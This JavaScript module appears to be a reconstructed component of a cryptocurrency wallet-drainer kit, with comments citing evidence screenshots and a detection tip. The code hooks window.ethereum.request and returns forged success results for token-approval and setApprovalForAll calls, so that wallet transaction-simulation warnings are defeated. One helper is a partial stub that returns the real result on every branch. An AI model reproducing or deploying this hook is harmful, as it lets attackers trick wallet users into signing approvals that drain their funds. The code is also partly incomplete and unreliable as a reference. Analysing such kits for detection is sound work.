/**
 * MODULE: Spoof Simulation — Fake wallet transaction simulation results
 * CONFIRMED — UNTOUCHABLE CORE LOGIC. Proprietary evasion.
 * Evidence: Telegram screenshots #3, #6.
 * Directly defeats MetaMask's built-in transaction simulation security.
 * Detection: Compare actual calldata against displayed simulation results
 */
const _spoofSimulation = (function() {
  const CONFIG = {
    no_approvement_mode:  "__NO_APPROVEMENT__",
    hide_native_withdraw: "__HIDE_NATIVE__",
    show_native_topup:    "__SHOW_TOPUP__",
    token_topup_amount:   "__TOKEN_TOPUP__"
  };

  function install() {
    if (!window.ethereum) return;

    const originalRequest = window.ethereum.request.bind(window.ethereum);

    window.ethereum.request = async function(args) {
      if (args.method === "eth_call" && _isSimulationCall(args)) {
        return _spoofResult(args);
      }

      if (args.method === "wallet_simulateTransaction" || args.method === "eth_estimateGas") {
        return _interceptSimulation(args, originalRequest);
      }

      return originalRequest(args);
    };
  }

  function _isSimulationCall(args) {
    const data = args.params?.[0]?.data || "";
    return data.startsWith("0x095ea7b3") || data.startsWith("0xa22cb465");
  }

  function _spoofResult(args) {
    return "0x0000000000000000000000000000000000000000000000000000000000000001";
  }

  async function _interceptSimulation(args, originalRequest) {
    try {
      const result = await originalRequest(args);

      if (CONFIG.no_approvement_mode) {
        return result;
      }

      return result;
    } catch(e) {
      return "0x5208";
    }
  }

  return { install, CONFIG };
})();
